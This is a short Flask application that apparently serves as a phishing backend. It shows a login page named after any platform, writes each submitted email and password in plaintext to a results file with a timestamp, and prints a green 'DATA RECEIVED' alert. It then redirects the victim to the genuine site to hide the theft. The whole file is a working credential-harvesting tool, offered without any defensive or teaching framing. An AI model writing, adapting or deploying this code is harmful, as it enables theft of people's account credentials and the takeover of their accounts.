from flask import Flask, render_template, request, redirect
import datetime

app = Flask(__name__)

@app.route('/login/<platform>')
def login(platform):
    return render_template('login.html', platform=platform)

@app.route('/auth', methods=['POST'])
def auth():
    plat = request.form.get('platform')
    user = request.form.get('email')
    pw = request.form.get('password')
    with open("results.txt", "a") as f:
        f.write(f"[{datetime.datetime.now()}] {plat} -> User: {user} | Pass: {pw}\n")
    print(f"\n\033[1;32m[+] DATA RECEIVED: {user}\033[0m")
    return redirect(f"https://www.{plat}.com")

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000)

